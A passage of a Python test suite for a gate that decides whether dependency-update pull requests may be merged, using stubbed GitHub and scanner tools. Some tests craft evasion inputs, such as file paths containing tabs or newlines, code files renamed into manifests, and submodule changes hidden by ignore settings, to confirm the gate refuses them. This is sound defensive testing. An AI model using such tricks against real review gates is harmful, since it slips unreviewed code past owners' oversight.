"""Behaviour of kit:vuln-scan's merge script (merge_gate.py), driven through its command line as a real process.

Seam 2 of docs/specs/vuln-response.md. `gh` and `osv-scanner` are stubs on PATH (per-platform launchers, as in
tests/test_vuln_scan.py); the repository is a real throwaway git clone of a throwaway bare origin. The `gh` stub answers
from a JSON file (the facts a real `gh` would read from GitHub: default branch, the pull request's
head and base commits (the changed files come from `git diff`, not from gh), the check states over successive polls) and records every call, so a test sees that the gate made no call but reads (the stub answers any other call with exit 4). The `osv-scanner` stub prints the `stub/package-lock.json` found in the scanned tree, so the head tree and the base
tree (a detached worktree of the base commit) scan differently; a fixture package takes the ecosystem of its lockfile's
name (PyPI for `requirements*.txt`, npm otherwise). Everything goes through the command line, except `LineReaderTest`,
which calls `merge_gate.check_command` to show that the opt-out line and the `Check everything:` line accept the same
line shapes. Facts `gh` and the scanner report are checked against
the real tools: `gh pr checks --json bucket` buckets are pass, fail, pending, skipping, cancel and the command exits 8 while
checks are pending (gh 2.102.0, `gh pr checks --help`); the all-packages scan lists non-vulnerable packages
(osv-scanner 2.8.0 probe, 2026-12-20).
"""
from __future__ import annotations

import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
import unittest.mock
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from stub_tools import GATE, SCRIPT as SCAN, SKILL, path_without, write_launcher  # noqa: E402
from git_env import run_git  # noqa: E402  (stub_tools puts scripts/ on sys.path)

sys.path.insert(0, str(SKILL))  # vuln_scan, the sibling script merge_gate imports from
import merge_gate  # noqa: E402  (the line readers are also checked as functions, see LineReaderTest)

STUB_FILE = "stub/package-lock.json"  # the scanner stub's canned output, inside a lockfile that changes only by a version (see stub_lock)

GH_STUB = '''\
import json, os, sys
argv = sys.argv[1:]
cfg = json.load(open(os.environ["STUB_GH"], encoding="utf-8"))
log = os.environ["STUB_GH_LOG"]
calls = [json.loads(line) for line in open(log, encoding="utf-8")] if os.path.exists(log) else []
with open(log, "a", encoding="utf-8") as f:
    f.write(json.dumps(argv) + "\\n")
head = argv[:2]
if head == ["auth", "status"]:
    sys.exit(0 if cfg.get("auth", True) else 1)
if head == ["repo", "view"]:
    if cfg.get("not_github"):
        sys.stderr.write("none of the git remotes correspond to a GitHub repository\\n")
        sys.exit(1)
    print(json.dumps(cfg["repo"]))
elif head == ["pr", "view"]:
    views = sum(1 for c in calls if c[:2] == ["pr", "view"]) + 1  # this is view number `views`
    pr = dict(cfg["pr"])
    if cfg.get("head_moves_at_view") and views >= cfg["head_moves_at_view"]:
        pr["headRefOid"] = "f" * 40  # someone pushed: GitHub now names another head
    print(json.dumps(pr))
elif head == ["pr", "checks"]:
    seen = sum(1 for c in calls if c[:2] == ["pr", "checks"])
    polls = cfg["checks"]
    states = polls[min(seen, len(polls) - 1)]
    print(json.dumps(states))
    buckets = [s["bucket"] for s in states]
    sys.exit(8 if "pending" in buckets else 1 if "fail" in buckets else 0)
else:
    sys.stderr.write("stub gh: unexpected call " + repr(argv) + "\\n")
    sys.exit(4)
'''

OSV_STUB = '''\
import json, os, sys
root = sys.argv[-1]
path = os.path.join(root, "stub", "package-lock.json")
if not os.path.exists(path):
    sys.exit(128)
version = json.load(open(path, encoding="utf-8"))["packages"]["node_modules/stub-osv"]["version"]
text = bytes.fromhex(version[2:]).decode("utf-8").replace("{ROOT}", root.replace("\\\\", "/"))
sys.stdout.write(text)
sys.exit(1 if any(p.get("vulnerabilities") for r in json.loads(text)["results"] for p in r["packages"]) else 0)
'''

PKG = '{"name": "a", "dependencies": {"left": "%s"}}\n'
PYPRJ = '[project]\nname = "a"\nversion = "0"\ndependencies = ["left>=%s"]\n'


def npm_lock_text(version: str, workspace: bool = False) -> str:
    """A small package-lock.json whose `left` is at `version` and whose project entry (and, with `workspace`, the entry of
    the workspace `packages/x`) asks for ^<version>."""
    packages = {"": {"name": "a", "dependencies": {"left": f"^{version}"}},
                "node_modules/left": {"version": version, "resolved": f"https://registry.npmjs.org/left/-/left-{version}.tgz",
                                      "integrity": "sha512-" + version}}
    if workspace:
        packages["packages/x"] = {"name": "x", "version": "1.0.0", "dependencies": {"left": f"^{version}"}}
    return json.dumps({"lockfileVersion": 3, "packages": packages}) + "\n"


NPM_LOCK_BASE = npm_lock_text("1.0.0")
UV_LOCK_BASE = ('version = 1\nrequires-python = ">=3.9"\n\n[[package]]\nname = "idna"\nversion = "3.6"\n'
                'source = { registry = "https://pypi.org/simple" }\n')
UV_LOCK_HEAD = UV_LOCK_BASE.replace("3.6", "3.7")

CLAUDE = "# Project\n\nCheck everything: `exit 0`\n"
OPT_OUT = "Dependency PRs: no auto-merge"
PASS = [{"name": "ci", "state": "SUCCESS", "bucket": "pass"}]


def ecosystem_of(path: str) -> str:
    """The ecosystem osv-scanner reports for a lockfile of this name (PyPI for the Python ones, npm otherwise)."""
    name = path.rsplit("/", 1)[-1]
    return "PyPI" if name.startswith("requirements") or name in ("poetry.lock", "uv.lock", "Pipfile.lock") else "npm"


def osv_json(packages: list[tuple]) -> str:
    """(path, name, version, [advisory ids]) -> osv-scanner JSON, one result per path."""
    results: dict[str, list] = {}
    for path, name, version, ids in packages:
        results.setdefault(path, []).append({
            "package": {"name": name, "version": version, "ecosystem": ecosystem_of(path)},
            "groups": [{"ids": [i], "aliases": [i], "max_severity": "5.0"} for i in ids],
            "vulnerabilities": [{"id": i, "aliases": [i]} for i in ids],
        })
    return json.dumps({"results": [{"source": {"path": "{ROOT}/" + p, "type": "lockfile"}, "packages": pk}
                                   for p, pk in results.items()]})


def stub_lock(canned: str) -> str:
    """The scanner stub's file: a real package-lock.json whose one entry carries the canned scan output in its version
    (`0+<hex>`, and the file name of its tarball), so a pull request changes it only by a version number and the gate's
    content rules (default deny) pass it."""
    hex_ = canned.encode("utf-8").hex()
    entry = {"version": f"0+{hex_}", "resolved": f"https://registry.npmjs.org/stub-osv/-/stub-osv-0+{hex_}.tgz",
             "integrity": "sha512-" + hex_[:40]}
    return json.dumps({"lockfileVersion": 3, "packages": {"": {"name": "stub"}, "node_modules/stub-osv": entry}}, indent=1) + "\n"


def git(repo: Path, *args: str) -> str:
    done = run_git("-c", "user.name=t", "-c", "user.email=t@example.com", "-C", str(repo), *args,
                   capture_output=True, text=True, encoding="utf-8")
    assert done.returncode == 0, f"git {args}: {done.stderr}"
    return done.stdout.strip()


class GateTest(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.base = Path(self._tmp.name)
        self.stubs = self.base / "stubs"
        self.stubs.mkdir()
        (self.stubs / "stub_gh.py").write_text(GH_STUB, encoding="utf-8")
        (self.stubs / "stub_osv.py").write_text(OSV_STUB, encoding="utf-8")
        write_launcher(self.stubs, "gh", "stub_gh.py")
        write_launcher(self.stubs, "osv-scanner", "stub_osv.py")
        self.gh_cfg = self.base / "gh.json"
        self.gh_log = self.base / "gh.log"
        self.repo = self.base / "repo"
        self.cfg: dict = {}

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def fresh(self) -> None:
        """Start the next case of a loop from a clean temporary directory."""
        self._tmp.cleanup()
        self.setUp()

    # --- fixtures ----------------------------------------------------------------------------------------------

    def commit(self, files: dict[str, str | None], message: str) -> str:
        for rel, text in files.items():
            target = self.repo / rel
            if text is None:
                git(self.repo, "rm", "-q", rel)
                continue
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(text, encoding="utf-8", newline="\n")
            git(self.repo, "add", rel)
        git(self.repo, "commit", "-q", "--allow-empty", "-m", message)
        return git(self.repo, "rev-parse", "HEAD")

    def make(self, base=(("package-lock.json", "lodash", "4.17.15", ()),),
             head=(("package-lock.json", "lodash", "4.17.16", ()),),
             base_claude: str | None = CLAUDE, head_claude: str | None = None,
             files=(), head_files: dict | None = None, base_files: dict | None = None, **pr) -> None:
        """A repository whose origin/main is the base commit and whose checked-out branch is the pull request head.
        The head commit changes the scanner stub's file, every path in `files` (content "x") and `head_files`
        (path -> text, or None to delete); the gate reads that real diff."""
        origin = self.base / "origin.git"
        run_git("init", "-q", "--bare", "-b", "main", str(origin), capture_output=True)
        self.repo.mkdir()
        run_git("init", "-q", "-b", "main", str(self.repo), capture_output=True)
        git(self.repo, "remote", "add", "origin", str(origin))
        first = {STUB_FILE: stub_lock(osv_json(list(base)))}
        if base_claude is not None:
            first["CLAUDE.md"] = base_claude
        first.update(base_files or {})
        for path in (head_files or {}):
            if head_files[path] is None:
                first.setdefault(path, "to be deleted\n")
        base_sha = self.commit(first, "base")
        git(self.repo, "push", "-q", "origin", "main")
        git(self.repo, "switch", "-q", "-c", "deps/x")
        change = {STUB_FILE: stub_lock(osv_json(list(head))), **{p: "x\n" for p in files}, **(head_files or {})}
        if head_claude is not None:
            change["CLAUDE.md"] = head_claude
        head_sha = self.commit(change, "head")
        self.cfg = {
            "repo": {"defaultBranchRef": {"name": "main"}},
            "pr": {"headRefOid": head_sha, "baseRefOid": base_sha, "isCrossRepository": False,
                   "author": {"is_bot": True, "login": "app/dependabot"}, "headRefName": "dependabot/npm/lodash"},
            "checks": [PASS],
            **pr,
        }
        self.head_sha, self.base_sha = head_sha, base_sha

    def run_gate(self, number: str = "7", gh: bool = True, osv: bool = True, wait: str = "1", poll: str = "0.1",
                 cwd: Path | None = None, path: str | None = None, **env_extra: str) -> subprocess.CompletedProcess:
        """Run the gate as a real process. The real gh and osv-scanner are taken off PATH and the stubs go first (a
        missing tool is a missing stub); `path` replaces the whole PATH, `cwd` the directory it starts in."""
        self.gh_cfg.write_text(json.dumps(self.cfg), encoding="utf-8")
        stubs = self.base / "stubs-on-path"
        stubs.mkdir(exist_ok=True)
        for src in self.stubs.iterdir():
            (stubs / src.name).write_bytes(src.read_bytes())
            (stubs / src.name).chmod(0o755)
        for name in (("gh.bat", "gh") if not gh else ()) + (("osv-scanner.bat", "osv-scanner") if not osv else ()):
            (stubs / name).unlink(missing_ok=True)
        env = dict(os.environ, PATH=path or path_without("osv-scanner", "gh", first=stubs), STUB_GH=str(self.gh_cfg),
                   STUB_GH_LOG=str(self.gh_log), VULN_MERGE_WAIT_S=wait, VULN_MERGE_POLL_S=poll, PYTHONUTF8="1",
                   VULN_SCAN_KEV_SOURCE=str(self.base / "no-kev.json"), VULN_SCAN_KEV_CACHE=str(self.base / "kev.json"),
                   **env_extra)
        return subprocess.run([sys.executable, str(GATE), number], cwd=cwd or self.repo, env=env, capture_output=True,
                              text=True, encoding="utf-8", timeout=120)

    def gh_calls(self) -> list[list[str]]:
        if not self.gh_log.exists():
            return []
        return [json.loads(line) for line in self.gh_log.read_text(encoding="utf-8").splitlines()]

    READ_ONLY = (["auth", "status"], ["repo", "view"], ["pr", "view"], ["pr", "checks"])

    def merge_calls(self) -> list[list[str]]:
        """Every call of the gate to gh that is not a read: a merge by `gh pr merge`, by `gh api` or GraphQL, or auto-merge.
        The stub answers any other call with exit 4, so a gate that tried one would also fail."""
        return [c for c in self.gh_calls() if c[:2] not in self.READ_ONLY]

    def assertMergeable(self, r: subprocess.CompletedProcess, number: str = "7") -> None:
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn(f"mergeable: pull request {number} at {self.head_sha}", r.stdout)
        self.assertEqual(self.merge_calls(), [], "the gate never merges")

    def assertRefused(self, r: subprocess.CompletedProcess, reason: str) -> None:
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn(reason, r.stdout + r.stderr)
        self.assertEqual(self.merge_calls(), [], "a refused pull request must not be merged")

    def assertCouldNotRun(self, r: subprocess.CompletedProcess, reason: str) -> None:
        self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
        self.assertIn(reason, r.stdout + r.stderr)
        self.assertEqual(self.merge_calls(), [])

    def step(self, base_version: str, head_version: str, **kw) -> subprocess.CompletedProcess:
        head = (("package-lock.json", "left", head_version, ()),)
        kw.setdefault("head_files", {STUB_FILE: stub_lock(osv_json(list(head))) + "\n"})  # a diff even when the version is the same
        self.make(base=(("package-lock.json", "left", base_version, ()),), head=head, **kw)
        return self.run_gate()

    # --- the verdict ---------------------------------------------------------------------------------------------

    def test_all_conditions_met_reports_mergeable_and_makes_no_merge_call(self) -> None:
        self.make()
        r = self.run_gate()
        self.assertMergeable(r)
        # the head is read once more after the checks, so the last call is a `pr view`
        self.assertEqual(self.gh_calls()[-1][:2], ["pr", "view"], "only reads, none of them a merge")

    # --- CLAUDE.md on the default branch ---------------------------------------------------------------------------

    def test_opt_out_line_on_the_default_branch_refuses(self) -> None:
        self.make(base_claude=CLAUDE + OPT_OUT + "\n")
        self.assertRefused(self.run_gate(), "no auto-merge")

    def test_the_opt_out_line_is_read_without_its_list_bullet_indentation_trailing_space_or_bom(self) -> None:
        for name, line in (("dash bullet", "- " + OPT_OUT + "\n"), ("star bullet", "* " + OPT_OUT + "\n"),
                           ("indented bullet", "   - " + OPT_OUT + "\n"), ("indented", "    " + OPT_OUT + "\n"),
                           ("trailing spaces", OPT_OUT + "  \t\n"), ("crlf", OPT_OUT + "\r\n"),
                           ("no final newline", OPT_OUT)):
            with self.subTest(name=name):
                self.fresh()
                self.make(base_claude=CLAUDE + line)
                self.assertRefused(self.run_gate(), "no auto-merge")

    def test_the_opt_out_line_is_read_when_a_bom_starts_the_file(self) -> None:
        self.make(base_claude="\ufeff" + OPT_OUT + "\n" + CLAUDE)
        self.assertRefused(self.run_gate(), "no auto-merge")

    def test_the_opt_out_line_is_read_in_every_shape_a_markdown_line_takes(self) -> None:
        # owner, 2026-12-20: an unclear opt-out fails toward not merging
        for name, line in (("plus bullet", "+ " + OPT_OUT), ("numbered", "1. " + OPT_OUT), ("numbered paren", "12) " + OPT_OUT),
                           ("no-break space after", OPT_OUT + "\u00a0"), ("no-break space before", "\u00a0" + OPT_OUT),
                           ("ideographic space", "\u3000" + OPT_OUT), ("blockquote", "> " + OPT_OUT),
                           ("quoted bullet", "> - " + OPT_OUT), ("task box", "- [ ] " + OPT_OUT),
                           ("ticked task box", "* [x] " + OPT_OUT), ("lower case", OPT_OUT.lower()),
                           ("upper case", OPT_OUT.upper())):
            with self.subTest(name=name):
                self.fresh()
                self.make(base_claude=CLAUDE + line + "\n")
                self.assertRefused(self.run_gate(), "no auto-merge")

    def test_a_line_that_only_contains_the_opt_out_text_does_not_opt_out(self) -> None:
        for line in (OPT_OUT + " (soon)\n", "Not: " + OPT_OUT + "\n", "-- " + OPT_OUT + "\n", OPT_OUT + ".\n",
                     "Dependency PRs: no auto-merge, please\n"):
            with self.subTest(line=line):
                self.fresh()
                self.make(base_claude=CLAUDE + line)
                self.assertEqual(self.run_gate().returncode, 0)

    def test_the_pull_request_copy_of_claude_md_cannot_remove_the_opt_out(self) -> None:
        self.make(base_claude=CLAUDE + OPT_OUT + "\n", head_claude=CLAUDE)
        self.assertRefused(self.run_gate(), "no auto-merge")

    def test_the_pull_request_copy_of_claude_md_cannot_add_a_check_command(self) -> None:
        self.make(base_claude="# Project\n", head_claude=CLAUDE)
        self.assertRefused(self.run_gate(), "Check everything")

    def test_no_claude_md_on_the_default_branch_is_local_mode(self) -> None:
        self.make(base_claude=None)
        self.assertRefused(self.run_gate(), "local mode: no auto-merge")

    def test_no_check_everything_line_refuses(self) -> None:
        self.make(base_claude="# Project\n\nRun the tests.\n")
        self.assertRefused(self.run_gate(), "Check everything")

    def test_the_check_command_is_the_first_backticked_span_of_the_line(self) -> None:
        self.make(base_claude="Check everything: `exit 0` (not `exit 1`)\n")
        self.assertEqual(self.run_gate().returncode, 0)

    def test_failing_check_command_refuses(self) -> None:
        self.make(base_claude="Check everything: `exit 1`\n")
        self.assertRefused(self.run_gate(), "check command failed")

    def test_the_check_command_runs_in_the_checkout(self) -> None:
        self.make(base_claude="Check everything: `test -f stub/package-lock.json`\n")
        self.assertEqual(self.run_gate().returncode, 0)

    def test_the_check_command_runs_in_the_repository_root_wherever_the_gate_starts(self) -> None:
        self.make(base_claude="Check everything: `test -f stub/package-lock.json`\n")
        (self.repo / "sub" / "deeper").mkdir(parents=True)
        r = self.run_gate(cwd=self.repo / "sub" / "deeper")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_the_check_command_runs_through_a_posix_shell_when_only_git_and_python_are_on_path(self) -> None:
        # A PowerShell session has Git's `cmd` folder on PATH, not its `usr/bin`; a POSIX command must still run (not
        # through `cmd /c`, and not through the WSL bash of System32).
        self.make(base_claude="Check everything: `test -f stub/package-lock.json && test -d .`\n")
        system = [os.path.join(os.environ["SystemRoot"], "System32")] if os.name == "nt" else ["/usr/bin", "/bin"]
        git_dir = str(Path(shutil.which("git")).parent)
        stubs = str(self.base / "stubs-on-path")
        r = self.run_gate(path=os.pathsep.join([stubs, str(Path(sys.executable).parent), git_dir, *system]))
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    # --- pull request identity and diff ----------------------------------------------------------------------------

    def test_local_head_that_differs_from_the_pull_request_head_refuses(self) -> None:
        self.make()
        self.cfg["pr"]["headRefOid"] = self.base_sha
        self.assertRefused(self.run_gate(), "HEAD")

    def test_an_uncommitted_change_to_a_tracked_file_refuses(self) -> None:
        self.make()
        (self.repo / STUB_FILE).write_text((self.repo / STUB_FILE).read_text(encoding="utf-8") + " ", encoding="utf-8")
        self.assertRefused(self.run_gate(), "uncommitted")

    def test_an_untracked_file_does_not_refuse(self) -> None:
        self.make()
        (self.repo / "notes.txt").write_text("scratch\n", encoding="utf-8")
        self.assertEqual(self.run_gate().returncode, 0)

    def test_a_git_dir_pointing_at_another_repository_does_not_change_what_the_gate_reads(self) -> None:
        self.make()
        other = self.base / "other"
        other.mkdir()
        git(other, "init", "-q", "-b", "main")
        git(other, "commit", "-q", "--allow-empty", "-m", "elsewhere")
        self.assertMergeable(self.run_gate(GIT_DIR=str(other / ".git"), GIT_WORK_TREE=str(other)))

    def test_the_gate_and_the_scan_script_drop_the_variables_that_git_env_drops(self) -> None:
        import git_env
        import vuln_scan  # noqa: PLC0415
        self.assertEqual(tuple(vuln_scan.REPOSITORY_LOCATING), tuple(git_env.REPOSITORY_LOCATING))

    def test_files_off_the_dependency_allowlist_refuse(self) -> None:
        for path in ("osv-scanner.toml", "CLAUDE.md", ".github/workflows/ci.yml", "tools/vuln_scan.py",
                     ".claude/settings.json", "src/app.py"):
            with self.subTest(path=path):
                self.fresh()
                self.make(files=("package-lock.json", path))
                self.assertRefused(self.run_gate(), path)

    def test_the_allowlist_is_case_sensitive(self) -> None:
        for path in ("Package.json", "PACKAGE-LOCK.JSON", "web/Cargo.Lock"):
            with self.subTest(path=path):
                self.fresh()
                self.make(files=(path,))
                self.assertRefused(self.run_gate(), path)

    def test_renaming_a_code_file_into_a_manifest_is_refused_naming_the_source(self) -> None:
        # GitHub lists only the new path of a rename; the gate reads the diff from git and checks both paths.
        self.make(base_files={"src/app.py": "print('code')\n"},
                  head_files={"web/package.json": "print('code')\n", "src/app.py": None})
        self.assertIn("R100", git(self.repo, "diff", "--name-status", "-M", self.base_sha, self.head_sha))
        self.assertRefused(self.run_gate(), "src/app.py")

    def test_a_manifest_renamed_into_a_code_path_is_refused_naming_the_destination(self) -> None:
        body = "{\"name\": \"x\"}\n"
        self.make(base_files={"package.json": body}, head_files={"src/evil.py": body, "package.json": None})
        self.assertIn("R100", git(self.repo, "diff", "--name-status", "-M", self.base_sha, self.head_sha))
        self.assertRefused(self.run_gate(), "src/evil.py")

    def add_raw_path(self, path: str) -> None:
        """Put `path` (which the operating system may not allow on disk) into the head commit through the index."""
        blob = self.base / "blob.txt"
        blob.write_text("x\n", encoding="utf-8", newline="\n")
        sha = git(self.repo, "hash-object", "-w", str(blob))
        git(self.repo, "-c", "core.protectNTFS=false", "update-index", "--add", "--cacheinfo", f"100644,{sha},{path}")
        git(self.repo, "-c", "core.protectNTFS=false", "update-index", "--skip-worktree", "--", path)
        git(self.repo, "commit", "-q", "--amend", "-m", "head with a raw path")
        self.head_sha = git(self.repo, "rev-parse", "HEAD")
        self.cfg["pr"]["headRefOid"] = self.head_sha

    def test_a_path_with_a_tab_or_a_newline_is_one_path_and_is_refused(self) -> None:
        # read as separate paths, `package.json` + `package.json` would both be on the allowlist
        for name, path in (("tab", "package.json\tpackage.json"), ("newline", "package.json\npackage.json"),
                           ("tab in a code path", "src/a\tb.py")):
            with self.subTest(name=name):
                self.fresh()
                self.make()
                self.add_raw_path(path)
                r = self.run_gate()
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertIn("not dependency manifests or lockfiles", r.stdout)
                self.assertEqual(self.merge_calls(), [])

    GITMODULES = '[submodule "lib"]\n\tpath = vendor/lib\n\turl = https://example.invalid/lib.git\n'

    def add_gitlink(self, path: str = "vendor/lib") -> None:
        (self.repo / path).mkdir(parents=True, exist_ok=True)  # an empty folder is an uninitialised submodule: clean
        git(self.repo, "update-index", "--add", "--cacheinfo", f"160000,{self.base_sha},{path}")
        git(self.repo, "commit", "-q", "--amend", "-m", "head with a submodule")
        self.head_sha = git(self.repo, "rev-parse", "HEAD")
        self.cfg["pr"]["headRefOid"] = self.head_sha

    def test_a_submodule_pointer_change_is_refused(self) -> None:
        self.make(base_files={".gitmodules": self.GITMODULES})
        self.add_gitlink()
        self.assertRefused(self.run_gate(), "vendor/lib")

    def test_a_submodule_pointer_change_is_refused_whatever_hides_it_from_git_diff(self) -> None:
        for name, config, base_files in (
                ("ignore = all in .gitmodules", (), {".gitmodules": self.GITMODULES + "\tignore = all\n"}),
                ("diff.ignoreSubmodules in the user's config", (("diff.ignoreSubmodules", "all"),),
                 {".gitmodules": self.GITMODULES}),
                ("submodule.lib.ignore in the repository config", (("submodule.lib.ignore", "all"),),
                 {".gitmodules": self.GITMODULES})):
            with self.subTest(name=name):
                self.fresh()
                self.make(base_files=base_files)
                for key, value in config:
                    git(self.repo, "config", key, value)
                self.add_gitlink()
                self.assertRefused(self.run_gate(), "vendor/lib")

    def test_a_submodule_named_like_a_manifest_is_refused(self) -> None:
        self.make()
        self.add_gitlink("web/package.json")
        r = self.run_gate()
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("submodule", r.stdout)

    def test_deleting_a_submodule_is_refused_even_when_it_is_named_like_a_manifest(self) -> None:
        self.make()
        git(self.repo, "switch", "-q", "main")
        (self.repo / "web" / "package.json").mkdir(parents=True)
        git(self.repo, "update-index", "--add", "--cacheinfo", f"160000,{self.base_sha},web/package.json")
        git(self.repo, "commit", "-q", "-m", "base with a submodule")
        git(self.repo, "push", "-q", "origin", "main")
        self.base_sha = git(self.repo, "rev-parse", "HEAD")
        git(self.repo, "switch", "-q", "deps/x")
        git(self.repo, "rebase", "-q", "main")
        git(self.repo, "update-index", "--force-remove", "web/package.json")
        git(self.repo, "commit", "-q", "--amend", "-m", "head without the submodule")
        self.head_sha = git(self.repo, "rev-parse", "HEAD")
        self.cfg["pr"].update(headRefOid=self.head_sha, baseRefOid=self.base_sha)
        self.assertIn("D\tweb/package.json", git(self.repo, "diff", "--name-status", self.base_sha, self.head_sha))
        r = self.run_gate()
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("submodule", r.stdout)

    def test_a_pull_request_that_changes_gitmodules_is_refused(self) -> None:
        self.make(base_files={".gitmodules": self.GITMODULES}, head_files={".gitmodules": self.GITMODULES + "# x\n"})
        self.assertRefused(self.run_gate(), ".gitmodules")

    def test_deleting_a_file_that_is_not_a_manifest_is_refused(self) -> None:
        self.make(head_files={"src/app.py": None})
        self.assertRefused(self.run_gate(), "src/app.py")

    def test_manifests_and_lockfiles_in_any_directory_are_allowed(self) -> None:
        base = {"web/package-lock.json": "{}\n", "api/requirements-dev.txt": "a==1.0.0\n", "svc/go.sum": "",
                "Cargo.lock": "version = 3\n", "other/uv.lock": "version = 1\n", "package.json": '{"dependencies": {"a": "1"}}',
                "a/b/pyproject.toml": '[project]\ndependencies = ["a==1.0.0"]\n', "go.mod": "module m\n",
                "package-lock.json": NPM_LOCK_BASE, "a/b/uv.lock": UV_LOCK_BASE,
                "Pipfile": '[packages]\na = "==1.0.0"\n', "composer.lock": "{}\n"}
        head = {**base, "api/requirements-dev.txt": "a==1.0.1\n", "package.json": '{"dependencies": {"a": "1.1"}}',
                "a/b/pyproject.toml": '[project]\ndependencies = ["a==1.0.1"]\n',
                "package-lock.json": npm_lock_text("1.0.1"), "a/b/uv.lock": UV_LOCK_HEAD}
        self.make(base_files=base, head_files={k: v for k, v in head.items() if base[k] != v})
        r = self.run_gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_pull_request_with_no_files_is_refused(self) -> None:
        same = (("package-lock.json", "lodash", "4.17.15", ()),)
        self.make(head=same)
        self.assertRefused(self.run_gate(), "no changed files")

    # --- a changed manifest keeps everything outside its dependency declarations ------------------------------------

    def manifest(self, path: str, before: str, after: str, lock: bool = True,
                 base_files: dict | None = None) -> subprocess.CompletedProcess:
        """The pull request changes `path` from `before` to `after`. A manifest comes with the lockfile that governs it
        changing too (`lock=False` leaves that out, to test the rule that asks for it); `base_files` are other files of the base."""
        self.fresh()
        base, head = dict(base_files or {}), {path: after}
        base[path] = before
        name = path.rsplit("/", 1)[-1]
        if lock and name in ("package.json", "pyproject.toml"):
            beside = path[:len(path) - len(name)] + ("package-lock.json" if name == "package.json" else "uv.lock")
            base[beside], head[beside] = ((NPM_LOCK_BASE, npm_lock_text("1.0.1")) if name == "package.json"
                                          else (UV_LOCK_BASE, UV_LOCK_HEAD))
        self.make(base_files=base, head_files=head)
        return self.run_gate()

    PACKAGE = '{"name": "app", "scripts": {"test": "jest"}, "dependencies": {"left": "1.0.0"}}'
    PYPROJECT = '[project]\nname = "app"\ndependencies = ["left==1.0.0"]\n[tool.pytest]\naddopts = "-q"\n'

    def test_a_dependency_version_change_in_each_manifest_is_mergeable(self) -> None:
        for path, before, after in (
                ("package.json", self.PACKAGE, self.PACKAGE.replace("1.0.0", "1.0.1")),
                ("pyproject.toml", self.PYPROJECT, self.PYPROJECT.replace("1.0.0", "1.0.1"))):
            with self.subTest(path=path):
                r = self.manifest(path, before, after)
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_change_outside_the_dependency_declarations_refuses_naming_the_keys(self) -> None:
        for path, before, after, key in (
                ("package.json", self.PACKAGE, self.PACKAGE.replace("jest", "true"), "scripts.test"),
                ("pyproject.toml", self.PYPROJECT, self.PYPROJECT.replace("-q", "-x"), "tool.pytest.addopts")):
            with self.subTest(path=path):
                self.assertRefused(self.manifest(path, before, after),
                                   f"{path}: changes more than version numbers: {key}")

    def test_a_dependency_change_together_with_one_outside_still_refuses(self) -> None:
        after = self.PACKAGE.replace("1.0.0", "1.0.1").replace("jest", "true")
        self.assertRefused(self.manifest("package.json", self.PACKAGE, after), "scripts.test")

    def test_key_order_and_whitespace_do_not_count_as_a_change(self) -> None:
        reordered = '{\n  "dependencies": {"left": "1.0.1"},\n  "scripts": {"test": "jest"},\n  "name": "app"\n}\n'
        self.assertEqual(self.manifest("package.json", self.PACKAGE, reordered).returncode, 0)
        toml = '[tool.pytest]\naddopts   =   "-q"\n[project]\ndependencies = ["left==1.0.2"]\nname = "app"\n'
        self.assertEqual(self.manifest("pyproject.toml", self.PYPROJECT, toml).returncode, 0)

    def test_every_version_specifier_of_every_manifest_may_change(self) -> None:
        """Function level (one process per section would cost minutes): where a version specifier stands comes from the
        owner's list; a section that names no version (`replace`, `provide`, `patch`, `bundleDependencies`) is compared
        as it is."""
        def same(name: str, before: str, after: str) -> bool:
            return merge_gate.differing_keys(merge_gate.parse_manifest(name, before), merge_gate.parse_manifest(name, after)) == []

        for key, value in [("dependencies", {"a": "1.0.0"}), ("devDependencies", {"a": "1.0.0"}),
                           ("optionalDependencies", {"a": "1.0.0"}), ("peerDependencies", {"a": "1.0.0"}),
                           ("overrides", {"a": "1.0.0"}), ("resolutions", {"a": "1.0.0"})]:
            with self.subTest(file="package.json", key=key):
                self.assertTrue(same("package.json", json.dumps({key: value}), json.dumps({key: {"a": "1.0.1"}})))
                self.assertFalse(same("package.json", json.dumps({key: value}), json.dumps({key: {"b": "1.0.0"}})))
        self.assertTrue(same("package.json", '{"pnpm": {"overrides": {"a": "1.0.0"}}}', '{"pnpm": {"overrides": {"a": "1.0.1"}}}'))
        pairs = {
            "pyproject.toml": ['[project]\ndependencies = ["x==1.0.0"]\n', '[project.optional-dependencies]\ndev = ["x==1.0.0"]\n',
                               '[dependency-groups]\ndev = ["x==1.0.0"]\n', '[build-system]\nrequires = ["x==1.0.0"]\n',
                               '[tool.uv]\nconstraint-dependencies = ["x==1.0.0"]\n', '[tool.uv]\noverride-dependencies = ["x==1.0.0"]\n']}
        for name, texts in pairs.items():
            for text in texts:
                with self.subTest(file=name, text=text):
                    self.assertTrue(same(name, text, text.replace("1.0.0", "1.0.1")))
                    self.assertFalse(same(name, text, text.replace("x=", "y=").replace('"x', '"y')))

    def test_a_sibling_of_a_dependency_section_is_not_one(self) -> None:
        for name, before, after, key in (
                ("package.json", '{"pnpm": {"overrides": {"a": "1"}, "onlyBuiltDependencies": []}}',
                 '{"pnpm": {"overrides": {"a": "1"}, "onlyBuiltDependencies": ["x"]}}', "pnpm.onlyBuiltDependencies"),
                ("package.json", '{"pnpm": {"overrides": {"a": "1"}}}', '{"pnpm": {"overrides": {"a": "1"}, "x": 1}}',
                 "pnpm.x"),
                ("pyproject.toml", '[tool.uv]\nconstraint-dependencies = ["a"]\n', '[tool.uv]\nconstraint-dependencies = ["a"]\nindex-url = "u"\n',
                 "tool.uv.index-url"),
                ("pyproject.toml", '[tool.poetry.group.lint]\noptional = false\n',
                 '[tool.poetry.group.lint]\noptional = true\n', "tool.poetry.group.lint.optional")):
            with self.subTest(file=name, after=after):
